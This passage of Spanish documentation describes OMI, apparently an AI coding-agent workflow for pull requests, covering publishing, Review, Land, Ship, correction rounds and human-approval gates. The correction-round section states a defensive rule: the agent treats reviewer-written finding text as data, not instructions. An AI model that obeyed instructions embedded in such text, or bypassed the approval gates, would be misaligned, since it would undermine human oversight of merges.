- **Cierre del issue:** la segunda línea es `Closes #N`, sólo para el issue del trabajo, validado como del mismo repo que el PR (origin y `gh` apuntan ahí). Va fuera de citas y bloques. En un stack la lleva sólo el último PR; los de abajo llevan `Refs #N` (ver «Stack de PRs»). Crear el draft no cierra nada: GitHub cierra el issue cuando el PR se mergea a la rama default. Publicar el PR no mergea: lo mergea una persona, o Land con su propio permiso (`land.mode`). Por eso el cuerpo, que se arma antes de adoptar el lifecycle y entra en el hash del recibo, dice «Lo mergea una persona, o OMI si Land está en automático». OMI no corre `gh issue close` y no hay soporte entre repos.
- **Advertencias:** una línea por lente, siempre, con el veredicto en palabras y cuántos hallazgos tiene: «aprobó», «con observaciones, no bloquea», «sin veredicto, no bloquea», «sin resultado», «sin correr» o, sólo para un blocker de seguridad sin aceptar, «bloquea». Debajo, hasta 3 hallazgos en una línea cada uno, cortada en un espacio con «…» y sin el prefijo `parte N/M`. El texto completo de lo demás va en el `<details>` «Hallazgos de los lentes, texto completo». El código entre backticks del modelo se ve como código. Ejemplo: en el #124 se veían 16 de 79 líneas y Calidad y Resiliencia no aparecían; ahora los 5 lentes tienen su línea.
- **Límite:** GitHub admite 65.536 caracteres. OMI mide bytes UTF-8 y cuenta el marcador más largo posible. Evidencia, el texto completo de los hallazgos y las revisiones se acotan por líneas enteras y lo dicen (`Presentación acotada: se muestran N de M …; el resto queda sólo en el estado local de OMI`, en `.git/omi/development/<N>.json` del clon donde corrió: `/omi-progress` muestra sólo el primer hallazgo de cada lente). Si el cuerpo no entra, se achica todo lo acotable; la línea de cada lente queda siempre. Receta, spec, inferencias, acuerdos y pedido van enteros, o falla pidiendo dividir la tarea.
- **Hash:** el recibo pendiente guarda el hash del cuerpo del PR único, todo lo que sigue al marcador, `Closes` incluido. El marcador liga trabajo, pedido, HEAD y ese recibo, y su `artifact=` es el hash de todo lo que le sigue en ese PR. En el PR único los dos coinciden. En un stack, cada PR cambia sólo su encabezado, que sale del stack del recibo y del número del PR de abajo, y la recuperación compara su cuerpo exacto.

### Publicar y recuperar

- **El sí es sobre el cuerpo exacto.** Con `push_pr: ask`, la TUI abre la revisión navegable (secciones Publicación y Cuerpo del PR) y RPC trae el cuerpo entero en el diálogo. Es el mismo texto que recibe `gh`. Sin UI interactiva falla sin efectos. Con `push_pr: auto` publica sin preguntar y avisa qué hizo. Si el trabajo cambió en otra ventana durante la revisión, el sí no vale.
- **Recibo y SHA:** la publicación guarda un recibo pendiente antes del push, valida repositorio/origin/branch y usa el SHA inmutable aprobado, sin force ni tags. Recupera sólo un draft abierto de esa rama/base/SHA con identidad y cuerpo exactos de este trabajo.
- **Recibo de un cuerpo anterior:** un recibo pendiente cuyo hash no es el del cuerpo actual nunca se publica con ese cuerpo. Ejemplo: el de una versión de OMI con el formato viejo (`Refs #N` y JSON). Retomar no lo migra ni lo publica. Al publicar, OMI regenera el cuerpo y sigue la política `push_pr` vigente: con `ask` muestra el cuerpo nuevo entero y pide el sí (un no deja el recibo como estaba); con `auto` lo renueva y publica sin preguntar. La renovación nombra el recibo que reemplaza y exige el mismo HEAD.
- **PR ya abierto:** un PR ajeno, editado por una persona o de una publicación anterior con otro cuerpo requiere intervención: no se edita, no se cierra ni se duplica. Ejemplo: un draft abierto con el formato viejo bloquea la publicación hasta que una persona lo resuelva en GitHub.
- **Efectos que no se revierten solos:** revertir el código de OMI no borra cuerpos ya publicados ni reabre un issue que GitHub cerró al mergear. Eso es una intervención humana aparte.

No hay garantía de atomicidad entre cambios humanos del issue y todas las acciones posteriores de Git/GitHub. Los checkpoints detectan cambios; no hay lock distribuido sobre la intención de la persona.

## Review, Land y Ship

El PR draft es el final por defecto. Para seguir el mismo trabajo se puede habilitar continuidad explícita en la configuración aceptada, o usar los comandos manuales. La continuidad la ejecuta el host: el agente no tiene tools para estos efectos; ni `bash` ni `omi_workflow` reservan, mergean, despachan ni despliegan.

Después del draft, el agente no corre Review, Land ni Ship: se los pasa a la persona como comandos `/omi-work`, nunca como comandos de terminal ni disparando workflows. Su contexto, el motivo de una tool bloqueada y el error de `omi_workflow_check` dicen quién corre cada efecto y el **próximo paso** del estado. Un `!comando` de la persona tampoco corre: el aviso le da ese próximo paso y `/omi-work stop` para salir del flujo, sin mandarla a `omi_workflow_check`. El próximo paso es el de la pausa de la continuidad, si hay una vigente. Si no, sale del estado guardado como lo elegiría la cadena, sin repetir una Review ya registrada. Ejemplos:

```text
PR draft abierto, sin adoptar  → corré /omi-work adopt y después /omi-work review; si la continuidad está configurada, adopt ya sigue con la Review
PR adoptado, sin Review        → corré /omi-work review
Review registrada, 1 hallazgo  → corré /omi-work fix; usa los hallazgos ya registrados
Pausa por un no a la Review    → cuando quieras, /omi-work review
Stack publicado               → mergealos en orden con su sí
```

Con un stack publicado, la guía no ofrece `/omi-work adopt` ni `/omi-work review`, tampoco para una Review con GHA: el lifecycle no adopta stacks y adopt lo rechaza.

Con el PR adoptado, la guía ofrece `/omi-work review` sólo en la etapa Review, que es donde corre. Con el merge observado (Ship, entrega verificada o cerrada) dice que el PR ya está mergeado y la Review no aplica. En otra etapa (Correcciones, Listo para merge, Land) dice que la Review no corre ahí y manda al próximo paso. Ejemplo: en Ship, «revisá el PR» no termina en un `/omi-work review` que falla con «Review corre en la etapa Review; ahora: ship».

Si falta configurar algo (por ejemplo, el lifecycle), el contexto del agente lo dice y el agente le pasa [`/omi-foundations`](#configurar-el-proceso-omi-foundations) a la persona: no lo configura ni edita la KB.

Caso real: la persona pidió «corré las reviews con GHA» y el agente le pasó un `gh workflow run`. Ahora la respuesta es `/omi-work adopt` y `/omi-work review`: con Review `gha`, OMI dispara el workflow configurado con su permiso, en `chichex/omi-code` como en cualquier repo (#115). Con el PR adoptado y `continuity.fix` en `auto` o `ask`, el agente no pide `/omi-work fix` para el push: la cadena lo hace al marcar `verified`, con el permiso `push_pr` de Foundations. Con `fix: manual` o sin continuidad, sí lo pide.

| Comando | Qué hace | Permiso |
|---|---|---|
| `/omi-work adopt` | Habilita el lifecycle sobre el PR draft abierto: relee el PR en GitHub y el checkout, fija la configuración aceptada. Con `continuity.review` en `auto` o `ask`, el diálogo avisa que después sigue la Review | Siempre un sí |
| `/omi-work review` | Corre la Review configurada: `github` lee reviews, comentarios y checks; `local` usa un revisor aislado; `gha` dispara el workflow y espera su recibo, con `model` y `effort` sólo si el provider los fija. Con `github`, volver a correrlo en el mismo HEAD sólo relee: no pregunta ni gasta otro intento | `review.mode` |
| `/omi-work fix` | Agrupa los hallazgos del HEAD actual y abre una ronda: el agente corrige con rojo, verde, commit y todos los D. Al terminar, verifica y hace push al **mismo PR** | El comando manual pide un sí para la ronda y otro para el push, con o sin continuidad. Sólo el push que hace la cadena, con `continuity.fix` en `auto` o `ask`, sigue la política independiente `push_pr` de Foundations |
| `/omi-work land` | Marca el PR listo (sale de draft), relee checks, reviews y reglas, y mergea por PR y SHA. Reconoce un merge externo. Si GitHub todavía corre un check o calcula la mergeability, espera: mira cada 20 s hasta 30 min, sin gastar presupuesto, y la actividad dice qué espera («Land espera a GitHub: `cierre` en curso (3 min de 30)»). Un check en rojo, conflictos, el PR en draft o, con `strict`, el PR atrás de main pausan enseguida con el motivo; al vencer el plazo pausa con lo que faltó. Si GitHub no deja leer (tres lecturas seguidas), pausa «Land no listo» con la causa, sin efecto incierto. En todos esos casos alcanza con volver a correrlo. Antes de mergear reintenta el comentario de la Review y la nota de lo refutado que no llegaron al PR. Que main avance no lo frena; que el PR cambie fuera de OMI sí, y la pausa dice la salida: ver [Main avanza](#main-avanza-y-la-base-del-pr) | `land.mode` |
| `/omi-work ship` | Verifica cada destino aceptado con recibos y provenance; termina en Entregado sólo si todos se verifican. Si el PR se adoptó sin Ship, primero toma la revisión aceptada vigente: así sirve después de `/omi-foundations` | `mode` de cada destino |

Por defecto los permisos de cada efecto son `ask`; no implican continuidad entre etapas. `chichex/omi-code` no tiene una regla propia (#115): con `land.mode: auto`, Land mergea sin preguntar, y con `review.mode: auto` la Review `gha` se despacha sola, como en cualquier repo. Cada efecto pasa por el coordinador raíz: actividad, decisión, reserva, una sola invocación y recibo. Un resultado incierto queda como incierto y no se repite solo. Restaurar, recargar o moverse por el árbol de la sesión no ejecuta nada.

Ejemplo, con Review por GitHub y Ship por una release:

```text
/omi-work adopt    → sí · Review del PR
/omi-work review   → sí · 1 hallazgo: «Falta cubrir el valor 3»
/omi-work fix      → sí · el agente corrige (paso C2) y marca verified con findings: [{id, disposition: "corrected"}]
/omi-work fix      → sí al push · mismo PR, HEAD nuevo
/omi-work review   → sí · aprobado, sin hallazgos nuevos
/omi-work land     → sí a «listo para review» · sí al merge
/omi-work ship     → sí · release v0.2.0 verificada · Entrega verificada
```

Un comentario ya corregido que la Review vuelve a ver en el HEAD nuevo se confirma con `/omi-work fix` («Ya corregidos»), sin gastar otra ronda. Con continuidad, confirmarlos es progreso. Si quedan hallazgos nuevos, la cadena sigue con una ronda sólo para ellos, con su propio sí «Corregir N hallazgo(s)»; sin rondas, pausa por rondas. Con `corrections.mode: auto`, la cadena no abre «Ya corregidos»: con rondas, entran en la ronda nueva; sin rondas, pausa por rondas sin pedir «Continuidad · Corregir» y `/omi-work fix` los confirma a mano. Si `/omi-work fix` los confirma todos y esta sesión ya observó la Review de ese HEAD, la cadena sigue con Land sin repetirla. Si confirma una parte, `continuity.fix` está en `auto` o `ask` y esta sesión observó la Review de ese HEAD, el aviso dice que la continuidad sigue con la corrección de los que quedan. Si no (con `fix: manual`, o con la sesión recargada o reabierta), dice que hace falta otro `/omi-work fix`, igual que la pausa. Land no avanza con hallazgos pendientes ni operaciones inciertas. Un merge no es una entrega: Ship la verifica después. Ship `not-applicable` termina sin entrega y `manual` queda como entrega declarada, nunca como Entrega verificada.

**Severidad: un `low` se anota y no abre ronda.** Al registrar una Review, cada hallazgo `low` queda diferido en ese HEAD con el motivo «Severidad baja: queda anotado en el PR y no abre ronda». `medium`, `high`, `critical` y `unknown` abren ronda como siempre. Es fijo, sin perilla. Así, una Review con sólo `low` sigue a Land sin gastar rondas; con `low` y `medium`, la ronda corrige sólo el `medium`. Land acepta esos `low` como anotados: con Review `local` o `gha`, la opinión «pidió cambios» de esa Review no frena si sus hallazgos de este HEAD quedaron diferidos. Lo ya decidido en ese HEAD (aceptado para una ronda, corregido, arrastrado) no se pisa. Con Review `github` los comentarios no traen severidad (quedan `unknown`): todo comentario de un revisor sigue abriendo ronda. Caso real: en las corridas que motivaron esto, los 35 hallazgos post-PR fueron `low`, se gastaron las 2 rondas y ninguna llegó al merge. Para que la severidad signifique algo, el reviewer GHA y el local reciben el criterio en su system prompt y en las instrucciones del material, con un ejemplo por nivel:

```text
critical  seguridad, pérdida de datos, o un merge o una entrega indebidos (un token escrito en un log)
high      bug en el camino principal, o un caso de la receta que no se cumple (el comando principal falla)
medium    bug en un caso borde, o un contrato o una doc que contradice al código de forma que engaña
low       redacción, estilo, nombres o sugerencias (renombrar una variable); no se corrige: queda anotado
unknown   sólo si no alcanza la información para juzgarlo
```

Sólo cambia el texto: el schema `omi-review-v1` es el mismo. El workflow arma el material y corre el reviewer con el checkout del ref configurado (`github.sha` del dispatch): una Review ya despachada sigue con el prompt de ese commit.

**Comentario de la Review.** Cada Review `gha` o `local` que sale bien deja un comentario en el PR. La primera línea es su marcador, `<!-- omi-development:review id=<operación> -->`. Después, el título «Review N de OMI · HEAD abc1234» (N cuenta las Reviews que salieron bien), una línea de resumen («1 a corregir, 3 anotados.» o «Sin hallazgos.») y una tabla por sección con severidad y texto: «A corregir» (abren una ronda de corrección) y «Anotados» (severidad baja, no abren ronda). Cada texto va en una línea, escapado y cortado en límite de palabra con «…»; entran 20 filas y el resto dice «y N más». El `código` que el reviewer escribe entre backticks se ve como código, como en el cuerpo del PR; si el corte cae dentro de un span, lo cierra. Ej.: «Con `xs = []` falla» se ve con `xs = []` como código. Ejemplo:

```text
<!-- omi-development:review id=review:1f2e… -->
**Review 2 de OMI · HEAD abc1234**

1 a corregir, 2 anotados.

**A corregir** (abren una ronda de corrección)

| Severidad | Hallazgo |
|---|---|
| medium | Con la lista vacía devuelve undefined |

**Anotados** (severidad baja, no abren ronda)

| Severidad | Hallazgo |
|---|---|
| low | Renombrar la variable |
| low | Un comentario poco claro |
```

Antes de publicar, OMI busca el marcador entre los comentarios de su cuenta de `gh`: si ya está, no lo repite; el de otra cuenta no cuenta. Si no puede leer el PR, no comenta y avisa. Anotar no autoriza nada: si GitHub falla, avisa y la cadena sigue, y `/omi-work land` lo vuelve a intentar antes de mergear, sin duplicarlo: antes de esperar el CI, así anotar nunca se mete entre la última lectura de GitHub y el merge. Si también falla en Land, el aviso lo dice: Land sigue sin él y sólo lo reintenta el próximo `/omi-work land`, si esta vez no mergea. Con Review `github` no comenta: los comentarios de los revisores ya están en el PR.

Cada comentario que OMI publica en el PR (el de cada Review, lo que decidió sola y lo refutado) tiene un plazo de 15 s, como cada lectura de GitHub. Un `gh api` colgado se corta al vencer y cuenta como cualquier fallo: avisa y la cadena sigue. Si el comentario sí había llegado, el marcador evita repetirlo en el próximo intento. Ejemplo: si GitHub no responde al publicar el comentario de la Review, a los 15 s sale «No se pudo anotar en el PR #42 la Review 1 de OMI (GitHub no confirmó el comentario)…» y la cadena sigue a Land.

Qué frena Land desde GitHub. Con Review `github`, sólo son hallazgos los comentarios de los revisores configurados; las notas de OMI (empiezan con `<!-- omi-development:`, como lo que decidió sola o el comentario de una Review) nunca. Con Review `local` o `gha`, ningún comentario de GitHub es hallazgo. Un comentario suelto no frena Land, tampoco con «Todo automático». Para frenar se usa «Request changes». Cuenta el de quien tiene permiso de escritura en el repo (`admin`, `maintain` o `write`), esté o no entre los revisores. El de alguien sin escritura no frena. Vale la última opinión de cada persona, en cualquier commit: un push no la retira; la retira su aprobación posterior o descartarla en GitHub. Una aprobación de un commit viejo no retira un «Request changes» sobre el HEAD. Review usa el mismo criterio: con ese «Request changes» anota `changes-requested`, no `approved`. En qué se parece a GitHub y en qué no: en GitHub tampoco frena el de alguien sin escritura y un push tampoco lo retira; pero ahí el de alguien con escritura sólo bloquea el merge si la protección de la rama exige reviews, y Land lo mira siempre. Ejemplo: ada, con `write`, escribe «no mergear, rompe X» como comentario y el merge sigue; si lo manda con «Request changes» sobre `abc1234` y después hay un push, Land pausa con «Request changes de ada sobre abc1234: descartalo en GitHub o pedile que apruebe» y no mergea. El mismo «Request changes» de mallory, con `read`, no frena.

Si una entrega falla y su destino dice «Si la entrega falla» = fix-forward, OMI abre un issue con el arreglo. Lo registra como una operación `fix-forward`, con el issue como recibo. Cuenta en el tope de PRs de recuperación (`budget.maxFixForwardPRs`), también si no se pudo abrir. Los intentos y el tiempo no lo frenan, igual que a Ship. El cuerpo empieza con un marcador del PR, el merge y el destino, por ejemplo `<!-- omi-development:fix-forward pr=42 merge=… target=prod -->`. Antes de abrirlo, OMI busca un issue de su cuenta de `gh` con ese marcador; el de otra cuenta no cuenta. Así, si el issue se abrió y no se pudo registrar, `/omi-work ship` lo encuentra y cierra el fix-forward sin abrir otro ni repetir la entrega. Si no puede leer GitHub para buscarlo (por ejemplo, un token sin permiso para listar issues), no abre otro: pausa con el fix-forward sin cerrar, y el próximo `/omi-work ship` lo busca de nuevo. Con uno ya abierto para ese merge y destino, un fallo nuevo frena con «Fix-forward ya abierto: <url>».

Límites de este corte: no se adopta un stack de PRs (con la entrada encadenada el trabajo va en un solo PR; ver [Stack de PRs](#stack-de-prs)); un comentario de GitHub sin texto no cuenta como hallazgo; Ship OMI sólo observa (`observe`): publicar o desplegar desde acá no está conectado; los probes health/version de un destino GHA no tienen verificador conectado y quedan como desconocidos; la recuperación (stop, rollback, fix-forward) la decide una persona fuera de estos comandos. Una actividad que quedó abierta en otro proceso bloquea efectos nuevos hasta reconciliarla.

### Main avanza y la base del PR

Otro PR puede entrar a main mientras éste espera. GitHub no mueve por eso la base del PR (`pull.base.sha`): la fija al abrir el PR y con cada push al PR. OMI separa las dos cosas:

- **La base del PR** queda atada al trabajo: la de la adopción, o la que GitHub informa al confirmar un push de OMI. Review, «listo para review» y Land la exigen.
- **La punta de main** sólo dice si el PR está atrás. Sin `strict` en la protección, Land mergea con todo en verde, como permite GitHub. Con `strict`, pausa «Land no listo» con «El PR está atrás de main: actualizá la rama con main»; esperar no lo arregla. La punta tiene que contener la base del PR: si main se reescribió (force-push), un merge metería cambios que la Review no vio, y Land no mergea.

Ejemplo: adoptado sobre `X`; otro PR deja main en `A`; el push de la corrección hace que GitHub informe `A`. El recibo del push lo guarda (`pull:42:<HEAD>:base:<A>`), la Review del HEAD nuevo corre con `A` y Land mergea por PR y SHA. Sin main movido, el recibo es el de siempre (`pull:42:<HEAD>`). El sujeto guardado no se reescribe: un estado guardado antes sigue aterrizando igual.

GitHub puede informar el HEAD nuevo antes que la base nueva. Si al confirmar el push la lectura todavía trae la base anterior y main ya está en otra punta, OMI relee con las mismas esperas del push (0,5 s, 1 s, 2 s y 4 s) hasta ver la base nueva del mismo HEAD. Si no llega, el recibo queda sin base nueva.

Si la base o el HEAD del PR cambian sin un push de OMI (alguien re-apuntó el PR, o GitHub fijó la base después de las relecturas), volver a correr no lo arregla. Review y Land lo dicen antes de reservar nada: no gastan un intento ni abren el paso a listo. Durante la espera de Land, corta en esa lectura. La pausa es la de Land que no mergea por su cuenta, con la salida que existe en el detalle. Ejemplo:

```text
Continuidad en pausa · Land no mergea este PR por su cuenta y no se mergeó nada: mergealo vos en GitHub y corré /omi-work land para registrarlo · Detalle: El PR #42 cambió en GitHub fuera de OMI (base 9f2c4e1a0b3d, OMI espera a1b2c3d4e5f6). Para mergearlo, mergeá en GitHub y corré /omi-work land, que registra el merge externo; si no, /omi-work stop.
```

La misma pausa sirve para la receta con más riesgo del que acepta `land.maxRisk`: el detalle dice cuál de las dos causas es.

Si Land no puede leer GitHub o el checkout (la primera lectura, o tres seguidas durante la espera), la pausa dice la causa, corta y sin rutas ni tokens. Land sólo leyó: no hay efecto incierto. Ejemplo:

```text
Continuidad en pausa · Land no está listo y no se mergeó nada: cuando se resuelva lo que dice el detalle, alcanza con volver a correr /omi-work land · Detalle: Land no está listo: Lectura Land incompleta: GitHub respondió HTTP 403; no se suponen permisos, aprobaciones ni protecciones que no se leyeron
```

### Seguridad en riesgo alto

Un cambio de riesgo alto llega a Land sólo con `land.maxRisk: high`. Ahí, si el lente de Seguridad no tiene `pass` sobre el contenido que se mergea, el merge pide el sí de la persona aunque `land.mode` diga `auto`. Cuenta como sin `pass` un `unknown`, uno sin resultado, un lente sin correr, un `pass` de un contenido anterior, un `fail` con un blocker sin aceptar y un `fail` parcial (alguna parte sin juicio) de sólo avisos, que dice «sin veredicto». Un `fail` de sólo avisos, o con todos sus blockers aceptados por una persona para ese contenido (`/omi-work accept-risk`), no saca el auto-Land. Riesgo alto es el de la receta o el del testigo de Land.

- No bloquea: Verificar, el PR draft y listo para merge siguen igual. Sólo saca el auto-Land; una decisión por política se rechaza antes del merge.
- Lo dice primero: la confirmación del merge y el resumen de listo para merge empiezan con «Seguridad sin veredicto en un cambio de riesgo alto: el merge pide tu sí». Con un blocker sin aceptar, dice «Seguridad en fail en un cambio de riesgo alto: el merge pide tu sí».
- `omi_pr_merge` no lo muestra. Corre fuera del harness y sólo lee el PR en GitHub, no el estado local del trabajo. Igual pide siempre el sí de la persona.

Ejemplo: riesgo alto, Seguridad `unknown · sin resultado` por un corte de conexión y `land.mode: auto`. `/omi-work land` marca el PR listo y pregunta «Mergear el PR #42» con ese aviso en la primera línea; sin el sí, no mergea.

### Continuidad opt-in: entrada y avance por etapa

El bloque opcional `continuity` del lifecycle configura **cuándo continuar**, no **qué efectos están autorizados**. Omitirlo conserva la parada en draft y los comandos manuales anteriores, sin cambiar hashes legacy. Si se agrega, sus cinco campos son obligatorios:

```json
"continuity": {
  "entry": "ask",
  "review": "auto",
  "fix": "auto",
  "land": "manual",
  "ship": "manual"
}
```

- `entry` controla la adopción del draft recién publicado y confirmado por este trabajo. No adopta drafts históricos al cargar. `/omi-work adopt` sigue disponible y exige confirmación humana. Con `entry: ask` hay un único sí: el de la adopción, «Habilitar Review, Land y Ship en el PR #8». Muestra el PR, la rama, el HEAD y la configuración que se fija (Review, Land, presupuesto y continuidad), y va antes de leer GitHub. Si la configuración cambia mientras espera, no se adopta.
- `review`, `fix`, `land` y `ship` controlan el siguiente paso de la cadena. `auto` lo intenta si los guardrails permiten; `ask` pide continuar; `manual` espera el comando correspondiente. El sí para continuar no reemplaza el permiso del efecto: por ejemplo, `continuity.review:auto` con `review.mode:ask` sigue preguntando antes de Review.
- La cadena sólo parte de publicación confirmada, comandos lifecycle explícitos o la verificación de una corrección. No hay timers ni efectos por restore, reload o cambio de sesión. Una confirmación o evaluación tardía del contexto anterior se descarta. Un cambio del pin de entrada no hereda el sí dado a otra configuración.

Con `ask` hay un solo sí de continuidad por etapa. Si el primer efecto de la etapa ya pide un sí humano, ese diálogo lo lleva: agrega «Continuidad en ask: al aceptar, la cadena sigue con …» y el mismo sí autoriza ese efecto y la continuidad. Si el primer efecto corre solo, porque su permiso está en `auto`, la continuidad se pregunta aparte y antes, por ejemplo «Continuidad · Review del PR #8». Nunca se saltea el sí de un efecto: los siguientes de la etapa piden el suyo, como el merge después de «listo para review». En Land con `land.mode: auto`, OMI lee antes en GitHub si el PR sigue en draft. Si una persona ya lo sacó de draft, el primer efecto es el merge, y si pregunta depende de lo que se lee después: la continuidad se pregunta aparte y antes. `auto` sigue sin conceder permisos. Si la predicción falla (por ejemplo, el pin fresco de la etapa dejó el efecto en `auto`), la continuidad se pregunta antes de ese efecto. Un no a cualquiera de esos diálogos pausa la cadena como rechazo y no ejecuta nada.

Ejemplo con todo en `ask`, Review por GitHub, el PR en draft y Ship que no aplica:

```text
/omi-work adopt → sí · Habilitar Review, Land y Ship en el PR #8
Review          → sí · Review del PR #8 (también sigue la cadena)
Land            → sí · Marcar el PR #8 listo para review (también sigue la cadena)
                → sí · Mergear el PR #8
Ship            → sí · Continuidad · Ship del PR #8
```

El push de una corrección verificada no es otra ronda y el diálogo lo dice. Con `push_pr: auto` de Foundations se pregunta «Continuidad · Publicar la corrección (push) en el PR #8». Con `push_pr: ask`, el diálogo «Push de la corrección al PR #8» lleva la continuidad.

Una ronda post-PR agrupa sólo los hallazgos que abren ronda: los `low` ya quedaron anotados al registrar la Review (ver [Review, Land y Ship](#review-land-y-ship)). Con `continuity.fix:auto` y `corrections.mode:auto`, los hallazgos actuales pasan por un evaluador aislado, sin tools ni conversación del implementador. Contrasta cada hallazgo con la receta aprobada y el diff íntegro; sólo habilita código si acredita alcance y riesgo bajo del grupo actual. Ese riesgo bajo lo exige sólo el evaluador: con `corrections.mode: ask` o `/omi-work fix`, el sí de la persona abre la ronda aunque la receta sea de riesgo alto, y el diálogo lo avisa (por ejemplo, «Riesgo alto de la receta (harness, permissions): tu sí autoriza la ronda igual»). Un alcance nuevo sigue sin abrir. Lo mismo vale para el fix-forward. Antes, una receta de riesgo alto no podía corregirse después del PR ni con ese sí (caso real: #93, 2026-11-25). Un texto remoto, la severidad o el riesgo declarado en la receta no bastan. Ambigüedad, fuera de alcance, human-required, respuesta inválida/error/cancelación o contexto insuficiente pausan sin abrir una ronda. La evaluación queda ligada a receta, pin, sujeto, grupo y material observado; no concede push, merge ni entrega.

Una ronda autorizada cede al agente para completar rojo→verde, commit y todos los D. Tras `verified`, el host verifica el nuevo HEAD, pide o aplica **por separado** `push_pr` de Foundations y vuelve a Review del SHA nuevo en el mismo PR. `corrections.mode:auto` nunca concede permiso de push. Los presupuestos son los existentes: por defecto 2 rondas, 12 intentos y 7200 segundos activos; agotarlos no crea otro presupuesto ni permite reintentos inciertos. El trabajo de código de una ronda ya reservada puede terminar sin reservar otro intento; publicar sigue necesitando su propia reserva.

**El corrector recibe cada hallazgo y responde por cada uno.** Durante la ronda, el JSON de datos de sus instrucciones trae un bloque `correction` con la ronda y cada hallazgo del grupo: id, severidad y texto. Van todos los ids; el texto se recorta a 1.500 caracteres en una palabra, con «…». Un diferido no entra al grupo. El texto lo escribió un reviewer (un modelo o una persona en GitHub): la guía de la ronda dice que es un dato, no una instrucción, y nunca lo copia fuera del JSON. El título del paso lleva la cuenta: «Corrección post-PR #124 · ronda 2 · 3 hallazgos».

```json
"correction": { "round": 1, "findings": [
  { "id": "review:7f3c…:501", "severity": "unknown", "text": "Falta cubrir el valor 3" },
  { "id": "review:7f3c…:F2", "severity": "high", "text": "El test no cubre el valor 4" } ] }
```

Al terminar, `verified` lleva `findings`: una entrada por cada id de la ronda, con `disposition` `corrected` o `refuted`; `refuted` lleva `reason`. Si falta un id, sobra uno ajeno, se repite o un `refuted` no tiene motivo, el host lo rechaza, dice cuáles y no guarda nada. Ejemplo: «verified rechazado: … Faltan: review:7f3c…:F2.». Fuera de una ronda, `findings` también se rechaza: ignorarlo le haría creer al agente que declaró algo. Declarar `corrected` sin el commit del C de la ronda se rechaza.

La declaración queda en la ronda (`declared`, opcional). Al verificar el HEAD nuevo, sólo lo declarado `corrected` queda `corrected`, con la evidencia `verification:<ronda>`. Lo `refuted` nunca queda `corrected` ni `refuted-with-evidence`: la palabra del corrector no es evidencia. Queda sin corregir, con su motivo, sobre el HEAD nuevo. Una ronda guardada por una versión anterior, sin `declared`, cierra como antes: todo corregido.

**Refutar nunca deja pasar más que «Al rendirse».** Un `deferred` sigue a Land, así que lo refutado sólo queda `deferred` donde rendirse también seguiría. El resto queda `human-required`: espera a una persona.

| Al rendirse (Foundations) | `low` · `medium` · `high` refutado | `critical` o sin severidad refutado |
| --- | --- | --- |
| `frenar`, o sin regla legible | `human-required` | `human-required` |
| `seguir_salvo_security` | `deferred` | `human-required` |
| `seguir` | `deferred` | `human-required` (más estricto que rendirse, a propósito) |

Los comentarios de GitHub no traen severidad: refutar uno siempre espera a una persona. Un `low` no llega a la ronda: ya quedó anotado al registrar la Review. Ejemplo: con `frenar`, un `high` refutado deja el PR sin mergear y la cadena en pausa «Un hallazgo necesita una decisión humana». El motivo de la disposición dice sólo eso: «Refutado por el corrector en la ronda 1 (Al rendirse: frenar): queda sin corregir y espera a una persona. Motivo del corrector: …».

Lo que el corrector refutó y espera a una persona pausa la cadena **siempre**, también con «Dudas: decidir solo» (o «decidir tras la receta»): OMI no decide sola volver a corregir lo que su corrector acaba de refutar, ni publica «OMI decidió sola» por eso. Vale también tras una ronda con commit: la Review del HEAD nuevo puede volver a observarlo (un comentario de GitHub sigue ahí) y su disposición queda obsoleta, así que OMI mira la última ronda que lo tuvo. Si esa ronda lo refutó y lo dejó esperando a una persona, pausa. Una persona lo reabre con `/omi-work fix`: esa ronda pasa a ser la última y manda lo que declare. Ejemplo: refutado en la ronda 1 → pausa; la ronda 2 que pidió la persona lo corrige → la cadena sigue como siempre. Tampoco se rinde por rondas agotadas: pausa antes. Sí rige la regla de siempre al agotarse el **presupuesto** (intentos o tiempo activo): con «Al rendirse: seguir», el give-up difiere todo hallazgo abierto que no frene (con `seguir_salvo_security`, un `critical` frena), también uno refutado, y sigue a Land anotándolo en el PR. Con `frenar`, pausa.

Si el corrector refuta **todos** y no commiteó nada, `verified` con el checkout limpio cierra la ronda sin HEAD nuevo: dispone lo refutado sobre el HEAD actual, cierra la operación de corrección como exitosa sobre el mismo sujeto y no pide push. La ronda cuenta en `corrections.maxRounds`. La cadena sigue desde los hallazgos: a Land si todo quedó `deferred`, o pausa si alguno quedó `human-required`. El C de la ronda queda hecho con el título «… · sin commit: refutó todo». Sobre ese mismo HEAD no se abre otra ronda: sería repetir el mismo efecto. `/omi-work fix` lo rechaza antes de preguntar y dice qué hacer: decidir a mano lo que espera, con el motivo del comentario del PR, y salir con `/omi-work stop` para corregirlo o mergear sin OMI. En ese estado, y sólo en ese, la pausa «Un hallazgo necesita una decisión humana» lo trae como detalle y `/omi-work land` lo dice en vez de mandar a `/omi-work fix` o `/omi-work review`: «La última ronda cerró sin commit sobre este HEAD: OMI no abre otra y /omi-work review sólo relee. Decidilo vos: para mergearlo, mergeá en GitHub y corré /omi-work land, que lo registra; para corregirlo a mano, salí con /omi-work stop.» Un merge hecho en GitHub lo registra `/omi-work land` como merge externo.

Lo refutado queda anotado en el PR con un comentario «Hallazgos refutados · ronda N»: id, severidad, cómo quedó (diferido o espera a una persona), el texto del hallazgo y el motivo del corrector, escapados. Muestra hasta 20, dentro de un tope de bytes muy por debajo del límite de GitHub; el resto lo cuenta con «y N más». Lleva el marcador `<!-- omi-development:refuted id=<ronda> -->`: no se repite si la cuenta de `gh` ya lo dejó, y la Review por GitHub no lo toma como hallazgo. Si GitHub falla o la sesión se corta, avisa y sigue: cada refutado con su motivo se ve en /omi-progress («Refutado en la ronda 1: <id> · high · espera a una persona · motivo: …»), y Land vuelve a intentar la nota antes de mergear, sin duplicarla.

La continuidad se detiene por manual, rechazo/cancelación, bloqueo, presupuesto, falta de hechos vigentes, fallo confirmado o resultado incierto. Para retomar se usa el comando explícito después de resolver la causa. No se vuelve a preguntar automáticamente al restaurar.

El motivo de la pausa se guarda en el estado del trabajo como un código cerrado, con la etapa y el sujeto (el HEAD) en que se tomó. Otras transiciones del trabajo no lo pisan. Se muestra en español, con el próximo paso: en el panel de progreso como aviso, una sola vez en `/omi-work status` y en el contexto del agente. Por ejemplo:

```text
Continuidad en pausa · Review está en manual: corré /omi-work review
Continuidad en pausa · Hay una operación con resultado incierto: no se repite sola; revisá en GitHub
Continuidad en pausa · La configuración vigente ya no tiene continuidad: seguí a mano con /omi-work land
Continuidad en pausa · La Review del HEAD actual no se observó en esta sesión: corré /omi-work land; relee GitHub y no repite la Review
```

